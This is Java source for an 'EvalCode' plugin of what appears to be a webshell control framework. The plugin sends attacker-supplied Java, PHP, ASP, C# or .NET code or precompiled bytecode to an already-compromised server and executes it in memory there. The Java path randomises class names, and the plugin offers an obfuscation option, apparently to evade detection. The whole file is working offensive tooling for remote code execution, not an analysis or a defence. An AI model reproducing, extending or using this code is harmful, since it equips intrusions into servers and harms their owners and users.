package core.web.plugin.impl;

import core.Encoding;
import core.imp.Payload;
import core.shell.ShellEntity;
import core.web.plugin.WebPlugin;
import core.web.session.ShellSession;
import java.io.InputStream;
import java.nio.charset.StandardCharsets;
import java.util.Arrays;
import java.util.Base64;
import java.util.Collections;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.regex.Matcher;
import java.util.regex.Pattern;
import javassist.ClassPool;
import javassist.CtClass;
import shells.plugins.asp.AEvalCode;
import shells.plugins.php.PEvalCode;
import util.Javac;
import util.functions;
import util.http.ReqParameter;

/**
 * Headless dynamic code evaluator across Java, PHP, ASP, C#, and .NET Core payloads.
 */
public final class EvalCodePlugin implements WebPlugin {

    private static final Pattern CSHARP_CLASS_PATTERN = Pattern.compile("class\\s+([$_a-zA-Z][$_a-zA-Z0-9]*)\\s*");

    @Override
    public String getId() {
        return "eval_code";
    }

    @Override
    public String getName() {
        return "动态代码执行 (EvalCode)";
    }

    @Override
    public String getCategory() {
        return "execution";
    }

    @Override
    public String getDescription() {
        return "在目标端内存中直接编译/解释执行 Java / PHP / ASP / C# / .NET Core 代码或预编译字节码";
    }

    @Override
    public List<String> getSupportedPayloads() {
        return Collections.emptyList();
    }

    @Override
    public List<Map<String, Object>> getSchemaFields() {
        return Arrays.asList(
                WebPlugin.field("mode", "执行模式", "select", "source", true,
                        Arrays.asList("source", "binary"), null, null),
                WebPlugin.field("code", "源代码", "code",
                        "// Java: public class Run { public String toString(){ return \"ok\"; } }\n"
                                + "// PHP: echo phpversion();\n"
                                + "// C#: public class CustomClassName { public override string ToString(){ return \"ok\"; } }",
                        false, null, "输入对应语言源码", "java"),
                WebPlugin.field("typeName", "C#/.NET 入口类名", "text", "CustomClassName",
                        false, null, "仅 C# / NetCore 源码或 DLL 模式需要", null),
                WebPlugin.field("binaryBase64", "预编译字节码 (.class/.dll Base64)", "file_base64", "",
                        false, null, "mode=binary 时上传 .class 或 .dll", null),
                WebPlugin.field("javaTarget", "Java 目标版本", "select", "1.8", false,
                        Arrays.asList("1.6", "1.7", "1.8", "11", "17"), null, null),
                WebPlugin.field("randomClassName", "随机化 Java 类名", "boolean", true, false, null, null, null),
                WebPlugin.field("obfuscation", "混淆/兼容选项", "boolean", false, false, null, null, null)
        );
    }

    @Override
    public Map<String, Object> execute(ShellSession session, Map<String, Object> params) throws Exception {
        ShellEntity sh = session.ensureInitialized();
        Payload pl = sh.getPayloadModule();
        Encoding enc = Encoding.getEncoding(sh);
        String payloadName = sh.getPayload() == null ? "" : sh.getPayload();
        String mode = str(params, "mode", "source");
        String code = str(params, "code", "");
        String binaryB64 = str(params, "binaryBase64", "");

        String output;
        if (payloadName.contains("Java")) {
            output = execJava(session, pl, enc, mode, code, binaryB64, params);
        } else if (payloadName.contains("Php")) {
            PEvalCode phpEval = new PEvalCode();
            phpEval.init(sh);
            output = phpEval.eval(code);
        } else if (payloadName.contains("Asp")) {
            AEvalCode aspEval = new AEvalCode();
            aspEval.init(sh);
            output = aspEval.eval(code);
        } else if (payloadName.contains("CSharp") || payloadName.contains("NetCore")) {
            output = execDotNet(session, pl, enc, payloadName, mode, code, binaryB64, params);
        } else {
            throw new UnsupportedOperationException("EvalCode not supported on payload: " + payloadName);
        }

        Map<String, Object> res = new LinkedHashMap<String, Object>();
        res.put("payload", payloadName);
        res.put("output", output == null ? "" : output);
        return res;
    }

    private String execJava(ShellSession session, Payload pl, Encoding enc, String mode, String code,
                            String binaryB64, Map<String, Object> params) throws Exception {
        byte[] clsBytes;
        if ("binary".equalsIgnoreCase(mode) && !binaryB64.isEmpty()) {
            clsBytes = Base64.getDecoder().decode(binaryB64);
        } else {
            if (code.trim().isEmpty()) throw new IllegalArgumentException("Java code is required");
            String ver = str(params, "javaTarget", "1.8");
            clsBytes = Javac.compile(code, ver, true);
            if (clsBytes == null || clsBytes.length == 0) {
                throw new IllegalStateException("Java compilation failed");
            }
            if (boolVal(params, "randomClassName", true)) {
                ClassPool pool = new ClassPool();
                CtClass ct = pool.makeClass(new java.io.ByteArrayInputStream(clsBytes));
                ct.setName(functions.getRandomString(functions.randomInt(5, 15)));
                clsBytes = ct.toBytecode();
                ct.detach();
            }
        }
        try (InputStream in = EvalCodePlugin.class.getResourceAsStream("/shells/plugins/java/assets/EvalCode.classs")) {
            if (in == null) throw new IllegalStateException("Missing shells/plugins/java/assets/EvalCode.classs");
            byte[] pluginBytes = functions.readInputStreamAutoClose(in);
            if (!session.ensureIncluded("plugin.EvalCode", pluginBytes)) {
                throw new IllegalStateException("Failed to include plugin.EvalCode");
            }
        }
        ReqParameter rp = new ReqParameter();
        rp.add("classBytes", clsBytes);
        byte[] raw = pl.evalFunc("plugin.EvalCode", "eval", rp);
        return enc.Decoding(raw);
    }

    private String execDotNet(ShellSession session, Payload pl, Encoding enc, String payloadName,
                              String mode, String code, String binaryB64, Map<String, Object> params) throws Exception {
        boolean isNetCore = payloadName.contains("NetCore");
        String asset = isNetCore
                ? "/shells/plugins/netcore/assets/EvalCode.dll"
                : "/shells/plugins/csharp/assets/EvalCode.dll";
        try (InputStream in = EvalCodePlugin.class.getResourceAsStream(asset)) {
            if (in == null) throw new IllegalStateException("Missing asset: " + asset);
            byte[] dll = functions.readInputStreamAutoClose(in);
            if (!session.ensureIncluded("Run", dll)) {
                throw new IllegalStateException("Failed to include Run EvalCode.dll");
            }
        }

        ReqParameter rp = isNetCore ? ReqParameter.createInvokeMethodReqParameter() : ReqParameter.createParameter();
        String typeName = str(params, "typeName", "");
        if ("binary".equalsIgnoreCase(mode) && !binaryB64.isEmpty()) {
            byte[] dllBytes = Base64.getDecoder().decode(binaryB64);
            rp.add("dllBytes", dllBytes);
            rp.add("FullTypeName", typeName);
            byte[] raw = pl.evalFunc("Run", "run", rp);
            return enc.Decoding(raw);
        }

        if (code.trim().isEmpty()) throw new IllegalArgumentException("C# code is required");
        if (typeName.isEmpty()) {
            Matcher m = CSHARP_CLASS_PATTERN.matcher(code);
            typeName = m.find() ? m.group(1) : "CustomClassName";
        }
        if (isNetCore) {
            rp.add("codeBytes", code.getBytes(StandardCharsets.UTF_8));
            rp.add("FullTypeName", typeName);
            return enc.Decoding(pl.evalFunc("Run", "run", rp));
        } else {
            rp.add("codeBytes", code);
            rp.add("FullTypeName", typeName);
            return enc.Decoding(pl.evalFunc("Run", typeName, rp));
        }
    }

    private static String str(Map<String, Object> m, String k, String def) {
        Object v = m == null ? null : m.get(k);
        return v == null ? def : String.valueOf(v);
    }

    private static boolean boolVal(Map<String, Object> m, String k, boolean def) {
        Object v = m == null ? null : m.get(k);
        return v == null ? def : Boolean.parseBoolean(String.valueOf(v));
    }
}
